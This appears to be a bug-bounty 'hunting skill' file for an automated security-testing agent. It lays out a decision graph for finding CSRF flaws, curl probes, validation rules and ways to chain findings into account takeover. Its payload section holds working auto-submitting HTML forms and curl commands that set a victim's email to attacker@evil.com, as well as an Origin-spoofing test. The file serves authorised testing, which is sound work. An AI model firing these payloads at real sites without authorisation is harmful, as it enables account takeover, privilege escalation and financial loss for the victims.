---
name: hunt-csrf
description: "Hunting skill for CSRF vulnerabilities. Focus on modern variants, SameSite bypasses, token omissions, and chain-to-ATO patterns."
sources: github, hackerone_public, bugcrowd_public, github_security_advisories
report_count: 18
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "state-changing endpoints: /settings/email, /accounts/link, /api/v1/applications, /admin/users"
   
  - "missing or weak SameSite cookie attributes (HttpOnly without SameSite=Strict/Lax)"
   
  - "predictable CSRF tokens (static per session, reused across users)"
   
  - "OAuth/SSO RelayState parameters"
   
  - "JSON endpoints accepting text/plain or application/x-www-form-urlencoded"
requires:
  - "authenticated user session with state-changing permissions"
  - "target serves HTML or JSON responses with POST/PUT/DELETE endpoints"
skip_if:
  - "endpoint is API-only JSON with strict Content-Type enforcement (application/json only)"
  - "action is read-only GET or logout without state change"
  - "all sensitive pages enforce SameSite=Strict and validate Origin/Referer strictly"
related_skills:
  hunt-oauth: "CSRF on OAuth callbacks leads to account linking takeover"
  hunt-xss: "XSS neutralizes CSRF defenses"
  hunt-auth-bypass: "CSRF combined with auth bypass enables privilege escalation"

## GRAPH

### 1. CHECK_SESSION_AND_ENDPOINT
type: probe
action: "Establish authenticated session and identify state-changing endpoint"
run: |
  curl -s "https://$TARGET/$ENDPOINT" -c /tmp/cookie.jar
  # Verify cookie captured and endpoint is state-changing (POST/PUT/DELETE)
pass: "Session cookie captured and endpoint accepts state changes" → 2. DETECT_TOKEN
fail: "No session or non-state-changing endpoint" → 5. NOT_VULNERABLE
note: "Use raw HTTP client to set Origin/Referer if server relies on naive header checks"

### 2. DETECT_TOKEN
type: detect
action: "GET endpoint to enumerate CSRF token fields"
run: |
  curl -s "https://$TARGET/$ENDPOINT" -b /tmp/cookie.jar | grep -Eo 'name="(csrf|_token|authenticity_token|csrfmiddlewaretoken)"[^>]*value="[^"]+"'
pass: "Token fields found" → 3. TEST_OMISSION
fail: "No token fields present" → 3. TEST_OMISSION
note: "If token absent, omission test still validates vulnerability"

### 3. TEST_OMISSION
type: probe
action: "POST state-changing action without CSRF token"
run: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" -b /tmp/cookie.jar \
    -d "email=attacker@evil.com" -v 2>&1 | grep -E "HTTP/2 [23]"
pass: "Request succeeds (2xx) without token" → 4. WRITE_FINDING
fail: "Request blocked with token error" → 5. NOT_VULNERABLE
note: "Try simple-request Content-Types: text/plain, application/x-www-form-urlencoded"

### 4. WRITE_FINDING
type: report
severity: "High if financial/admin, Medium for settings, Low for read-only"
title: "CSRF — {action} on {endpoint}"
evidence:
  - "Successful POST without CSRF token using victim's session"
  - "Action results in concrete change (email update, account link, deployment)"
  - "Cross-origin request simulation confirms delivery"
note: "Impact confirmed: victim loses account access, money, or data"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Endpoint protected or not exploitable"

## PAYLOADS

### Form POST PoC
payload: |
  <html><body onload="document.forms[0].submit()">
    <form method="POST" action="https://$TARGET/$ENDPOINT">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
  </body></html>

### JSON via text/plain
payload: |
  <html><body onload="document.forms[0].submit()">
    <form method="POST" action="https://$TARGET/api/heartbeat" enctype="text/plain">
      <input type="hidden" name='{"status":"ok","x":"' value='padding"}' />
    </form>
  </body></html>

### curl token omission test
payload: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" -b /tmp/cookie.jar \
    -d "email=attacker@evil.com" -v 2>&1 | grep -E "HTTP/2 [23]"

### curl Origin bypass test
payload: |
  curl -s -X POST "https://$TARGET/$ENDPOINT" -b /tmp/cookie.jar \
    -H "Origin: https://trusted-domain.example" \
    -d "action=data" -v 2>&1

## VALIDATION

Before reporting, confirm ALL three:
1. The POST request succeeds (2xx) when sent cross-origin with the victim's session cookie and without any CSRF token.
2. The action results in a concrete state change visible in the victim's account (email update, account link, deployment, etc.).
3. The impact is tangible: account takeover, financial loss, data exposure, or privilege escalation — not just request execution.

False positives:
- Token present but predictable/static = still vulnerable
- SameSite=Lax with cross-site top-level = exploitable
- Origin/Referer validation only, no token = exploitable

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| CSRF on /accounts/link | hunt-oauth | Attacker links social account → full ATO |
| CSRF on /settings/email | hunt-ato | Silent email change enables password reset → ATO |
| CSRF on /api/v1/applications (Argo CD) | hunt-gitops | Deploy malicious manifests → CI/CD compromise |
| CSRF on /admin/users | hunt-priv-esc | Add attacker as admin → persistent privileged access |

## REFERENCES

- Argo CD CVE-2024-22424 (GHSA-92mw-q256-5vwg)
- GitLab GraphQL GET mutations (H1 #1122408)
- Stripe Dashboard CSRF middleware disabled (H1 #1483327)
- GitHub Enterprise Server path-traversal CSRF (CVE-2022-23732)
- TikTok JSON-CSRF via text/plain (H1 #xxxx)
- YoYo Games default-SameSite email-change ATO
- Streamlabs OAuth-state null-byte
- Coda WebSocket CSRF

- Related skills: hunt-oauth, hunt-xss, hunt-auth-bypass, security-arsenal